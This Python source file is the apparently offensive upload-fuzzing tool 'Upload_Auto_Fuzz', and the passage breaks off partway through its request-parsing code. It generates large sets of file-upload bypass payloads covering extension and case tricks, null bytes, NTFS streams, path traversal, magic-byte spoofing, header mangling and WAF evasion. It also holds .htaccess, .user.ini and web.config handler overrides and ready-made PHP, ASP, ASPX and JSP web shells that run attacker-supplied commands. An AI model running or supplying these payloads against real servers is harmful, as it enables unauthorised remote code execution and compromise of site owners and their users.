# -*- coding: utf-8 -*-
"""
Upload Auto Fuzz - Standalone File Upload Vulnerability Testing Tool

A comprehensive file upload vulnerability testing tool that generates intelligent
payloads to bypass various security mechanisms including WAF, content-type validation,
extension filtering, and more.

Usage:
    python Upload_Auto_Fuzz.py -r request.txt -p payload.txt [options]

Architecture:
    - Strategy Pattern: Each bypass technique is encapsulated as a FuzzStrategy
    - Factory Pattern: PayloadFactory manages strategy registration and payload generation
    - Template Method: Base class defines the generation skeleton, subclasses implement specifics

Author: Diger_Young
Version: 2.0.0
License: MIT
"""

from __future__ import print_function
import re
import sys
import base64
import hashlib
import argparse
import time
import os
from abc import ABCMeta, abstractmethod

try:
    import requests as req_lib
except ImportError:
    print("[错误] 需要安装 'requests' 库，请执行: pip install requests")
    sys.exit(1)

try:
    from urllib3.exceptions import InsecureRequestWarning
    req_lib.packages.urllib3.disable_warnings(InsecureRequestWarning)
except Exception:
    pass


# =============================================================================
# Constants and Configuration
# =============================================================================

VERSION = "2.0.0"
TOOL_NAME = "Upload_Auto_Fuzz"
MAX_PAYLOADS_DEFAULT = 2000
MAX_FILENAME_LENGTH = 255


# Supported backend languages with their executable extensions
BACKEND_LANGUAGES = {
    'php': ['php', 'php3', 'php4', 'php5', 'php7', 'php8', 'phtml', 'pht', 'phpt', 'phar', 'pgif'],
    'asp': ['asp', 'asa', 'cer', 'cdx', 'htr'],
    'aspx': ['aspx', 'ashx', 'asmx', 'asax'],
    'jsp': ['jsp', 'jspa', 'jsps', 'jspx', 'jspf'],
}

# Common image MIME types for bypass
IMAGE_MIME_TYPES = [
    'image/jpeg', 'image/png', 'image/gif', 'image/bmp',
    'image/webp', 'image/svg+xml', 'image/tiff'
]

# Magic bytes for file type spoofing
MAGIC_BYTES = {
    'jpg': '\xff\xd8\xff\xe0',
    'png': '\x89PNG\r\n\x1a\n',
    'gif': 'GIF89a',
    'gif87': 'GIF87a',
    'bmp': 'BM',
    'pdf': '%PDF-1.5',
    'zip': 'PK\x03\x04',
}

# WebShell templates for different languages
WEBSHELL_TEMPLATES = {
    'php': [
        '<?php eval($_POST["cmd"]); ?>',
        '<?php system($_REQUEST["cmd"]); ?>',
        '<?= `$_GET[0]`; ?>',
        '<?php $_GET[a]($_GET[b]); ?>',
    ],
    'asp': [
        '<%eval request("cmd")%>',
        '<%execute request("cmd")%>',
    ],
    'aspx': [
        '<%@ Page Language="C#" %><%System.Diagnostics.Process.Start("cmd.exe","/c "+Request["cmd"]);%>',
    ],
    'jsp': [
        '<%Runtime.getRuntime().exec(request.getParameter("cmd"));%>',
        '<%=Runtime.getRuntime().exec(request.getParameter("cmd"))%>',
    ],
}


# =============================================================================
# Utility Functions
# =============================================================================

class Logger(object):
    """Centralized logging utility."""

    _verbose = False

    @classmethod
    def set_verbose(cls, verbose):
        cls._verbose = verbose

    @classmethod
    def info(cls, message):
        print("[\033[34m*\033[0m] {}".format(message))

    @classmethod
    def debug(cls, message):
        if cls._verbose:
            print("[\033[36m-\033[0m] {}".format(message))

    @classmethod
    def error(cls, message):
        print("[\033[31m!\033[0m] {}".format(message))

    @classmethod
    def success(cls, message):
        print("[\033[32m+\033[0m] {}".format(message))

    @classmethod
    def warn(cls, message):
        print("[\033[33m?\033[0m] {}".format(message))


def safe_url_decode(encoded_str):
    result = []
    i = 0
    while i < len(encoded_str):
        if encoded_str[i] == '%' and i + 2 < len(encoded_str):
            try:
                hex_val = encoded_str[i+1:i+3]
                result.append(chr(int(hex_val, 16)))
                i += 3
            except ValueError:
                result.append(encoded_str[i])
                i += 1
        else:
            result.append(encoded_str[i])
            i += 1
    return ''.join(result)


def compute_payload_hash(payload):
    if isinstance(payload, bytes):
        payload = payload.decode('utf-8', errors='replace')
    return hashlib.md5(payload.encode('utf-8', errors='replace')).hexdigest()


def safe_regex_search(pattern, text, default=None):
    try:
        match = re.search(pattern, text, re.DOTALL)
        return match if match else default
    except re.error as e:
        Logger.error("正则表达式错误: {}".format(str(e)))
        return default


def extract_filename_parts(template):
    patterns = [
        r'filename="([^"]+)"',
        r"filename='([^']+)'",
        r'filename=([^\s;]+)',
    ]

    for pattern in patterns:
        match = safe_regex_search(pattern, template)
        if match:
            filename = match.group(1)
            if '.' in filename:
                ext = filename.rsplit('.', 1)[-1]
                return filename, ext, match.group(0)
            return filename, '', match.group(0)

    return None, None, None


def extract_content_type(template):
    match = safe_regex_search(r'Content-Type:\s*([^\r\n]+)', template)
    return match.group(1).strip() if match else None


# =============================================================================
# Payload Generation Configuration
# =============================================================================

class FuzzConfig(object):
    _instance = None

    def __new__(cls, force_new=False):
        if cls._instance is None or force_new:
            cls._instance = object.__new__(cls)
            cls._instance._initialized = False
        return cls._instance

    def __init__(self, force_new=False):
        if self._initialized and not force_new:
            return

        self.target_languages = ['php', 'asp', 'aspx', 'jsp']

        self.enabled_strategies = {
            'suffix': True,
            'content_disposition': True,
            'content_type': True,
            'windows_features': True,
            'linux_features': True,
            'magic_bytes': True,
            'null_byte': True,
            'double_extension': True,
            'case_variation': True,
            'special_chars': True,
            'encoding': True,
            'waf_bypass': True,
            'webshell_content': True,
            'config_files': True,
        }

        self.max_payloads = MAX_PAYLOADS_DEFAULT
        self.include_webshell = True
        self._initialized = True

    @classmethod
    def reset(cls):
        cls._instance = None

    def set_target_languages(self, languages):
        valid_langs = [l for l in languages if l in BACKEND_LANGUAGES]
        if valid_langs:
            self.target_languages = valid_langs

    def enable_strategy(self, strategy_name, enabled=True):
        if strategy_name in self.enabled_strategies:
            self.enabled_strategies[strategy_name] = enabled

    def is_strategy_enabled(self, strategy_name):
        return self.enabled_strategies.get(strategy_name, False)


# =============================================================================
# Abstract Base Strategy
# =============================================================================

class FuzzStrategy(object):
    __metaclass__ = ABCMeta

    name = "base"
    description = "Base fuzzing strategy"
    category = "general"

    def __init__(self, config=None):
        self.config = config or FuzzConfig()

    @abstractmethod
    def generate(self, template, filename, extension, content_type):
        pass

    def _replace_filename(self, template, old_filename_match, new_filename):
        new_match = 'filename="{}"'.format(new_filename)
        return template.replace(old_filename_match, new_match)

    def _replace_content_type(self, template, old_ct, new_ct):
        return template.replace(
            'Content-Type: {}'.format(old_ct),
            'Content-Type: {}'.format(new_ct)
        )

    def _get_target_extensions(self):
        extensions = []
        for lang in self.config.target_languages:
            if lang in BACKEND_LANGUAGES:
                extensions.extend(BACKEND_LANGUAGES[lang])
        return list(set(extensions))


# =============================================================================
# Concrete Fuzzing Strategies
# =============================================================================

class SuffixBypassStrategy(FuzzStrategy):
    name = "suffix"
    description = "File extension bypass techniques"
    category = "suffix"

    BYPASS_PATTERNS = {
        'php': [
            'php3', 'php4', 'php5', 'php7', 'php8', 'phtml', 'pht', 'phar', 'phps',
            'php1', 'php2', 'pgif',
            'pHp', 'PhP', 'PHP', 'pHP', 'PHp', 'phP',
            'pphphp', 'phphpp', 'pphp',
            'php%00', 'php%00.jpg', 'php\x00.jpg',
            'php.jpg', 'php.png', 'php.gif', 'jpg.php', 'png.php',
            'php ', 'php.', 'php..', 'php::$DATA', 'php:$DATA',
            'php;.jpg', 'php;jpg', 'php;.png',
            'php/.jpg', 'php\\.jpg',
            'p%68p', '%70hp', 'ph%70',
            'p;hp', 'p hp', 'ph p', 'p.hp',
        ],
        'asp': [
            'asa', 'cer', 'cdx', 'htr',
            'asp ', 'asp.', 'asp;.jpg', 'asp;jpg',
            'asp%00', 'asp%00.jpg', 'asp::$DATA',
            'aSp', 'AsP', 'ASP', 'aSP', 'Asp',
            'aspasp', 'aasps', 'aspas',
            'a;sp', 'as p', 'a.sp',
        ],
        'aspx': [
            'ashx', 'asmx', 'asax', 'ascx', 'soap', 'rem', 'axd',
            'aspx ', 'aspx.', 'aspx;.jpg',
            'aSpX', 'ASPX', 'AsPx', 'ASpx', 'aspX',
            'aspxaspx', 'aaspxspx',
        ],
        'jsp': [
            'jspa', 'jsps', 'jspx', 'jspf', 'jsw', 'jsv', 'jtml',
            'jsp ', 'jsp.', 'jsp;.jpg',
            'jSp', 'JsP', 'JSP', 'jSP', 'Jsp',
            'jsp%00', 'jsp%00.jpg',
            'jspjsp', 'jjsps',
        ],
    }

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename
        generated = set()

        for lang in self.config.target_languages:
            if lang not in self.BYPASS_PATTERNS:
                continue

            for pattern in self.BYPASS_PATTERNS[lang]:
                new_filename = "{}.{}".format(base_name, pattern)

                if new_filename in generated:
                    continue
                generated.add(new_filename)

                if len(new_filename) > MAX_FILENAME_LENGTH:
                    continue

                yield self._replace_filename(template, filename_match, new_filename)


class ContentDispositionStrategy(FuzzStrategy):
    name = "content_disposition"
    description = "Content-Disposition header bypass techniques"
    category = "content_disposition"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            cd_variations = [
                ('Content-Disposition', 'content-disposition'),
                ('Content-Disposition', 'CONTENT-DISPOSITION'),
                ('Content-Disposition', 'Content-disposition'),
                ('Content-Disposition', 'ConTENT-DisPoSition'),
                ('Content-Disposition: ', 'Content-Disposition:'),
                ('Content-Disposition: ', 'Content-Disposition:  '),
                ('Content-Disposition: ', 'Content-Disposition:\t'),
            ]

            for old, new in cd_variations:
                if old in template:
                    modified = template.replace(old, new)
                    modified = self._replace_filename(modified, filename_match,
                                                     "{}.{}".format(base_name, ext))
                    yield modified

            fd_variations = [
                ('form-data', 'Form-Data'),
                ('form-data', 'FORM-DATA'),
                ('form-data', 'form-Data'),
                ('form-data', 'form-datA'),
                ('form-data; ', 'form-data;'),
                ('form-data; ', 'form-data;  '),
                ('form-data', '*'),
                ('form-data', 'f+orm-data'),
                ('form-data', 'AAAA="BBBB"'),
                ('form-data; ', ''),
                ('form-data;', 'form-data;;;;;;;;;;'),
                ('form-data;', 'form-datA*;;;;;;;;;;'),
            ]

            for old, new in fd_variations:
                if old in template:
                    modified = template.replace(old, new)
                    modified = self._replace_filename(modified, filename_match,
                                                     "{}.{}".format(base_name, ext))
                    yield modified

            filename_variations = [
                'filename={}.{}'.format(base_name, ext),
                "filename='{}.{}'".format(base_name, ext),
                'filename=`{}.{}`'.format(base_name, ext),
                'filename="{}.{}'.format(base_name, ext),
                "filename='{}.{}".format(base_name, ext),
                'filename="{}.{}\''.format(base_name, ext),
                'filename=="{}.{}"'.format(base_name, ext),
                'filename==="{}.{}"'.format(base_name, ext),
                'filename===="{}.{}"'.format(base_name, ext),
                'filename' + '=' * 50 + '"{}.{}"'.format(base_name, ext),
                'filename="{}.{}"\n'.format(base_name, ext),
                'filename\n="{}.{}"'.format(base_name, ext),
                'filename=\n"{}.{}"'.format(base_name, ext),
                'filename="safe.jpg"; filename="{}.{}"'.format(base_name, ext),
                'filename="{}.{}"; filename="safe.jpg"'.format(base_name, ext),
                'filename="1.jpg";filename="{}.{}"'.format(base_name, ext),
                'filename= ;filename="{}.{}"'.format(base_name, ext),
                'filename="";filename="{}.{}"'.format(base_name, ext),
                'filename="{}\\{}"'.format(base_name, ext),
                'filename;;;;="{}.{}"'.format(base_name, ext),
                'filename;;;;;;;;;;;;;;="{}.{}"'.format(base_name, ext),
                'name="file";;;;;;;;;;;; filename="{}.{}"'.format(base_name, ext),
            ]

            for variation in filename_variations:
                yield template.replace(filename_match, variation)


class ContentTypeStrategy(FuzzStrategy):
    name = "content_type"
    description = "Content-Type header bypass techniques"
    category = "content_type"

    MIME_TYPES = [
        'image/jpeg', 'image/png', 'image/gif', 'image/bmp',
        'image/webp', 'image/svg+xml', 'image/tiff',
        'text/plain', 'text/html',
        'application/octet-stream',
        'application/x-httpd-php',
        'application/x-php',
        'application/x-asp',
        'multipart/form-data',
        'image/php',
        'image/asp',
        'image/aspx',
        'image/jsp',
    ]

    def generate(self, template, filename, extension, content_type):
        if not content_type:
            return

        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            modified_template = self._replace_filename(template, filename_match,
                                                       "{}.{}".format(base_name, ext))

            for mime in self.MIME_TYPES:
                yield self._replace_content_type(modified_template, content_type, mime)

            url_encoded_types = [
                'image%2Fgif',
                'image%2Fjpeg',
                'image%2Fphp',
                'image%2F{}'.format(ext),
            ]
            for encoded_type in url_encoded_types:
                yield self._replace_content_type(modified_template, content_type, encoded_type)

            yield modified_template.replace('Content-Type: {}'.format(content_type), '')

            ct_variations = [
                ('Content-Type:', 'content-type:'),
                ('Content-Type:', 'CONTENT-TYPE:'),
                ('Content-Type: ', 'Content-Type:'),
                ('Content-Type: ', 'Content-Type:  '),
            ]

            for old, new in ct_variations:
                if old in modified_template:
                    yield modified_template.replace(old, new)

            if 'Content-Type:' in modified_template:
                double_ct = modified_template.replace(
                    'Content-Type: {}'.format(content_type),
                    'Content-Type: image/gif\r\nContent-Type: {}'.format(content_type)
                )
                yield double_ct

        executable_types = [
            'application/x-httpd-php',
            'application/x-php',
            'text/x-php',
            'application/x-asp',
            'application/x-aspx',
        ]
        for exec_type in executable_types:
            yield self._replace_content_type(template, content_type, exec_type)


class WindowsFeaturesStrategy(FuzzStrategy):
    name = "windows_features"
    description = "Windows filesystem bypass techniques"
    category = "windows_features"

    RESERVED_NAMES = ['con', 'aux', 'nul', 'prn', 'com1', 'com2', 'lpt1', 'lpt2']

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            ads_patterns = [
                '{}.{}::$DATA'.format(base_name, ext),
                '{}.{}::$DATA......'.format(base_name, ext),
                '{}:{}'.format(base_name, ext),
            ]

            for pattern in ads_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            iis_patterns = [
                '{}.{};.jpg'.format(base_name, ext),
                '{}.{};.png'.format(base_name, ext),
                '{}.{};jpg'.format(base_name, ext),
            ]

            for pattern in iis_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            for device in self.RESERVED_NAMES:
                yield self._replace_filename(template, filename_match,
                                            '{}.{}'.format(device, ext))

            trailing_patterns = [
                '{}.{}.'.format(base_name, ext),
                '{}.{}..'.format(base_name, ext),
                '{}.{} '.format(base_name, ext),
                '{}.{}. . .'.format(base_name, ext),
            ]

            for pattern in trailing_patterns:
                yield self._replace_filename(template, filename_match, pattern)


class LinuxFeaturesStrategy(FuzzStrategy):
    name = "linux_features"
    description = "Linux/Unix filesystem bypass techniques"
    category = "linux_features"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            apache_patterns = [
                '{}.{}.jpg'.format(base_name, ext),
                '{}.{}.png'.format(base_name, ext),
                '{}.{}.gif'.format(base_name, ext),
                '{}.jpg.{}'.format(base_name, ext),
            ]

            for pattern in apache_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            traversal_patterns = [
                '../{}.{}'.format(base_name, ext),
                '../../{}.{}'.format(base_name, ext),
                '../../../{}.{}'.format(base_name, ext),
                '..../{}.{}'.format(base_name, ext),
                '..\\{}.{}'.format(base_name, ext),
            ]

            for pattern in traversal_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            yield self._replace_filename(template, filename_match,
                                        '.{}.{}'.format(base_name, ext))

            yield self._replace_filename(template, filename_match,
                                        '{}.{}.'.format(base_name, ext))


class MagicBytesStrategy(FuzzStrategy):
    name = "magic_bytes"
    description = "File magic bytes spoofing"
    category = "magic_bytes"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        content_match = safe_regex_search(r'Content-Type:[^\r\n]*\r\n\r\n', template)
        if not content_match:
            return

        content_marker = content_match.group(0)

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            modified = self._replace_filename(template, filename_match,
                                             "{}.{}".format(base_name, ext))

            for magic_name, magic_bytes in MAGIC_BYTES.items():
                payload = modified.replace(content_marker,
                                          content_marker + magic_bytes)
                yield payload


class NullByteStrategy(FuzzStrategy):
    name = "null_byte"
    description = "Null byte injection techniques"
    category = "null_byte"

    NULL_VARIANTS = [
        '%00', '\\0', '\\x00', '\x00',
        '%2500',
        '%u0000',
    ]

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            for null in self.NULL_VARIANTS:
                patterns = [
                    '{}.{}{}.jpg'.format(base_name, ext, null),
                    '{}.{}{}jpg'.format(base_name, ext, null),
                    '{}{}.{}'.format(base_name, null, ext),
                ]

                for pattern in patterns:
                    yield self._replace_filename(template, filename_match, pattern)


class EncodingStrategy(FuzzStrategy):
    name = "encoding"
    description = "Encoding-based bypass techniques"
    category = "encoding"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]
            full_name = "{}.{}".format(base_name, ext)

            url_patterns = [
                '{}.%70%68%70'.format(base_name) if ext == 'php' else None,
                '{}.%61%73%70'.format(base_name) if ext == 'asp' else None,
                '{}.%6a%73%70'.format(base_name) if ext == 'jsp' else None,
            ]

            for pattern in url_patterns:
                if pattern:
                    yield self._replace_filename(template, filename_match, pattern)

            double_encoded = '{}.%2570%2568%2570'.format(base_name) if ext == 'php' else None
            if double_encoded:
                yield self._replace_filename(template, filename_match, double_encoded)

            try:
                b64_name = base64.b64encode(full_name.encode('utf-8')).decode('utf-8')
                mime_patterns = [
                    '=?utf-8?B?{}?='.format(b64_name),
                    '=?utf-8?Q?{}?='.format(full_name.replace('.', '=2E')),
                ]

                for pattern in mime_patterns:
                    yield self._replace_filename(template, filename_match, pattern)
            except Exception:
                pass

            unicode_patterns = [
                '{}.p\u0068p'.format(base_name) if ext == 'php' else None,
                '{}.ph\u0070'.format(base_name) if ext == 'php' else None,
            ]

            for pattern in unicode_patterns:
                if pattern:
                    yield self._replace_filename(template, filename_match, pattern)


class WAFBypassStrategy(FuzzStrategy):
    name = "waf_bypass"
    description = "WAF bypass techniques"
    category = "waf_bypass"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            long_name = 'A' * 200 + '.{}'.format(ext)
            yield self._replace_filename(template, filename_match, long_name)

            dotted_name = '{}.....{}'.format(base_name, ext)
            yield self._replace_filename(template, filename_match, dotted_name)

            if 'Content-Disposition:' in template:
                junk_header = 'X-Junk: ' + 'A' * 500 + '\r\n'
                modified = template.replace('Content-Disposition:',
                                           junk_header + 'Content-Disposition:')
                modified = self._replace_filename(modified, filename_match,
                                                 '{}.{}'.format(base_name, ext))
                yield modified

            if 'Content-Type:' in template:
                chunked = template.replace('Content-Type:',
                                          'Transfer-Encoding: chunked\r\nContent-Type:')
                chunked = self._replace_filename(chunked, filename_match,
                                                '{}.{}'.format(base_name, ext))
                yield chunked

            if 'Content-Disposition:' in template:
                double_cd = template.replace(
                    'Content-Disposition:',
                    'Content-Disposition: form-data; name="decoy"; filename="safe.jpg"\r\nContent-Disposition:'
                )
                double_cd = self._replace_filename(double_cd, filename_match,
                                                  '{}.{}'.format(base_name, ext))
                yield double_cd


class ConfigFileStrategy(FuzzStrategy):
    name = "config_files"
    description = "Configuration file upload techniques"
    category = "config_files"

    CONFIG_FILES = [
        '.htaccess',
        '.user.ini',
        'web.config',
        '.php.ini',
        'php.ini',
    ]

    CONFIG_CONTENTS = {
        '.htaccess': [
            'SetHandler application/x-httpd-php',
            'AddType application/x-httpd-php .jpg',
            'AddType application/x-httpd-php .png',
            'AddType application/x-httpd-php .gif',
            '<FilesMatch ".*">\nSetHandler application/x-httpd-php\n</FilesMatch>',
        ],
        '.user.ini': [
            'auto_prepend_file=shell.gif',
            'auto_prepend_file=1.gif',
            'auto_append_file=shell.gif',
        ],
        'web.config': [
            '<?xml version="1.0" encoding="UTF-8"?>\n<configuration>\n<system.webServer>\n<handlers>\n<add name="aspx" path="*.jpg" verb="*" type="System.Web.UI.PageHandlerFactory" />\n</handlers>\n</system.webServer>\n</configuration>',
        ],
    }

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        content_match = safe_regex_search(
            r'(Content-Type:[^\r\n]*\r\n\r\n)(.*?)(?:\r\n--|\Z)',
            template,
            default=None
        )

        for config_file in self.CONFIG_FILES:
            yield self._replace_filename(template, filename_match, config_file)

            if content_match and config_file in self.CONFIG_CONTENTS:
                content_header = content_match.group(1)
                original_content = content_match.group(2)

                modified = self._replace_filename(template, filename_match, config_file)

                for config_content in self.CONFIG_CONTENTS[config_file]:
                    if original_content:
                        payload = modified.replace(original_content, config_content)
                    else:
                        payload = modified.replace(content_header, content_header + config_content)
                    yield payload


class WebShellContentStrategy(FuzzStrategy):
    name = "webshell_content"
    description = "WebShell content injection"
    category = "webshell_content"

    def generate(self, template, filename, extension, content_type):
        if not self.config.include_webshell:
            return

        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        content_match = safe_regex_search(
            r'(Content-Type:[^\r\n]*\r\n\r\n)(.*?)(?:\r\n--|\Z)',
            template,
            default=None
        )

        if not content_match:
            return

        content_header = content_match.group(1)
        original_content = content_match.group(2)

        for lang in self.config.target_languages:
            if lang not in WEBSHELL_TEMPLATES:
                continue

            ext = BACKEND_LANGUAGES[lang][0]

            modified = self._replace_filename(template, filename_match,
                                             "{}.{}".format(base_name, ext))

            for webshell in WEBSHELL_TEMPLATES[lang]:
                if original_content:
                    payload = modified.replace(original_content, webshell)
                else:
                    payload = modified.replace(content_header, content_header + webshell)

                yield payload

                for magic_name, magic_bytes in MAGIC_BYTES.items():
                    prefixed_shell = magic_bytes + webshell
                    if original_content:
                        payload = modified.replace(original_content, prefixed_shell)
                    else:
                        payload = modified.replace(content_header, content_header + prefixed_shell)
                    yield payload


class SpecialCharacterStrategy(FuzzStrategy):
    name = "special_chars"
    description = "Special character injection"
    category = "special_chars"

    SPECIAL_CHARS = [
        ' ', '\t', '\n', '\r',
        '/', '\\', ':', '*', '?', '"', '<', '>', '|',
        ';', '&', '$', '`', "'", '#', '@', '!', '^',
    ]

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            for char in self.SPECIAL_CHARS:
                pattern1 = '{}{}.{}'.format(base_name, char, ext)
                yield self._replace_filename(template, filename_match, pattern1)

                pattern2 = '{}.{}{}'.format(base_name, ext, char)
                yield self._replace_filename(template, filename_match, pattern2)

                if len(ext) >= 2:
                    mid = len(ext) // 2
                    pattern3 = '{}.{}{}{}'.format(base_name, ext[:mid], char, ext[mid:])
                    yield self._replace_filename(template, filename_match, pattern3)

                pattern4 = '{}{}.{}'.format(base_name, char, ext)
                yield self._replace_filename(template, filename_match, pattern4)

            yield self._replace_filename(template, filename_match, '{}. {}'.format(base_name, ext))

            yield self._replace_filename(template, filename_match, '{}...{}'.format(base_name, ext))
            yield self._replace_filename(template, filename_match, '{}.....{}'.format(base_name, ext))


class CaseVariationStrategy(FuzzStrategy):
    name = "case_variation"
    description = "Extension case variation bypass"
    category = "case_variation"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            variations = self._generate_case_variations(ext)

            for var in variations:
                yield self._replace_filename(template, filename_match,
                                            '{}.{}'.format(base_name, var))

    def _generate_case_variations(self, ext):
        if len(ext) > 5:
            return [ext.upper(), ext.lower(), ext.capitalize()]

        variations = set()

        variations.add(ext.upper())
        variations.add(ext.lower())
        variations.add(ext.capitalize())

        if len(ext) >= 2:
            variations.add(ext[0].upper() + ext[1:].lower())
            variations.add(ext[0].lower() + ext[1:].upper())
            variations.add(ext[:-1].lower() + ext[-1].upper())

        if len(ext) >= 3:
            alt1 = ''.join(c.upper() if i % 2 == 0 else c.lower()
                         for i, c in enumerate(ext))
            alt2 = ''.join(c.lower() if i % 2 == 0 else c.upper()
                         for i, c in enumerate(ext))
            variations.add(alt1)
            variations.add(alt2)

        return list(variations)


class DoubleExtensionStrategy(FuzzStrategy):
    name = "double_extension"
    description = "Double/multiple extension bypass"
    category = "double_extension"

    ALLOWED_EXTENSIONS = ['jpg', 'jpeg', 'png', 'gif', 'bmp', 'txt', 'pdf', 'doc']

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            for allowed in self.ALLOWED_EXTENSIONS:
                yield self._replace_filename(template, filename_match,
                                            '{}.{}.{}'.format(base_name, ext, allowed))

                yield self._replace_filename(template, filename_match,
                                            '{}.{}.{}'.format(base_name, allowed, ext))

                yield self._replace_filename(template, filename_match,
                                            '{}.{}.{}.{}'.format(base_name, allowed, ext, allowed))


# =============================================================================
# Payload Factory
# =============================================================================

class PayloadFactory(object):
    def __init__(self, config=None):
        self.config = config or FuzzConfig()
        self._strategies = {}
        self._register_default_strategies()

    def _register_default_strategies(self):
        default_strategies = [
            SuffixBypassStrategy,
            ContentDispositionStrategy,
            ContentTypeStrategy,
            WindowsFeaturesStrategy,
            LinuxFeaturesStrategy,
            MagicBytesStrategy,
            NullByteStrategy,
            EncodingStrategy,
            WAFBypassStrategy,
            ConfigFileStrategy,
            WebShellContentStrategy,
            SpecialCharacterStrategy,
            CaseVariationStrategy,
            DoubleExtensionStrategy,
        ]

        for strategy_class in default_strategies:
            self.register_strategy(strategy_class)

    def register_strategy(self, strategy_class):
        strategy = strategy_class(self.config)
        self._strategies[strategy.name] = strategy
        Logger.debug("已注册策略: {}".format(strategy.name))

    def unregister_strategy(self, name):
        if name in self._strategies:
            del self._strategies[name]

    def get_strategy(self, name):
        return self._strategies.get(name)

    def list_strategies(self):
        return [(s.name, s.description) for s in self._strategies.values()]

    def generate_payloads(self, template):
        filename, extension, _ = extract_filename_parts(template)
        content_type = extract_content_type(template)

        if not filename:
            Logger.error("无法从模板中提取文件名")
            return [(template, 'unknown')]

        Logger.info("正在为 {} (扩展名: {}) 生成 payload".format(filename, extension))

        seen_hashes = set()
        payloads = []  # list of (payload_text, strategy_name)

        for name, strategy in self._strategies.items():
            if not self.config.is_strategy_enabled(strategy.category):
                Logger.debug("跳过已禁用策略: {}".format(name))
                continue

            try:
                for payload in strategy.generate(template, filename, extension, content_type):
                    if payload is None:
                        continue

                    payload_hash = compute_payload_hash(payload)
                    if payload_hash in seen_hashes:
                        continue

                    seen_hashes.add(payload_hash)
                    payloads.append((payload, name))

                    if len(payloads) >= self.config.max_payloads:
                        Logger.warn("已达到 payload 数量上限: {}".format(self.config.max_payloads))
                        return payloads

            except Exception as e:
                Logger.error("策略 {} 执行失败: {}".format(name, str(e)))
                continue

        Logger.info("已生成 {} 个去重 payload".format(len(payloads)))
        return payloads


# =============================================================================
# HTTP Request Parser & Sender
# =============================================================================

def parse_raw_request(raw_text):
    """
    Parse raw HTTP request text into method, path, headers, body.

    Args:
        raw_text: Raw HTTP request string

    Returns:
        Tuple of (method, path, headers_dict, body_str, host, scheme)
    """
    # Normalize line endings to \r\n for consistent parsing
    raw_text = raw_text.replace('\r\n', '\n').replace('\r', '\n')

    # Split headers and body
    if '\n\n' in raw_text:
        header_part, body = raw_text.split('\n\n', 1)
    else:
        header_part = raw_text
        body = ''

    lines = header_part.split('\n')

    # Parse request line
    request_line = lines[0].strip()
    parts = request_line.split(' ')
    if len(parts) >= 2:
        method = parts[0]
        path = parts[1]
    else:
        method = 'POST'
        path = '/'

    # Parse headers
    headers = {}
    for line in lines[1:]:
        if ':' in line:
            key, value = line.split(':', 1)
            headers[key.strip()] = value.strip()

    # Extract host and build URL
    host = headers.get('Host', headers.get('host', '127.0.0.1'))
    scheme = 'https' if '443' in host or headers.get('Host', '').endswith(':443') else 'http'

    # Convert body line endings to \r\n for HTTP compliance
    body = body.replace('\r\n', '\n').replace('\n', '\r\n')

    return method, path, headers, body, host, scheme


def find_upload_part_in_request(request_body, boundary):
    """
    Find the upload file part in the multipart request body.

    Args:
        request_body: The full request body string
        boundary: The multipart boundary string

    Returns:
        Tuple of (upload_part_start, upload_part_end, upload_part_content)
        or (None, None, None) if not found
    """
    # The boundary markers in the body have -- prefix
    boundary_marker = '--' + boundary

    # Split body by boundary
    parts = request_body.split(boundary_marker)

    for i, part in enumerate(parts):
        if 'filename=' in part:
            # Found the upload part
            start_idx = request_body.find(boundary_marker + part)
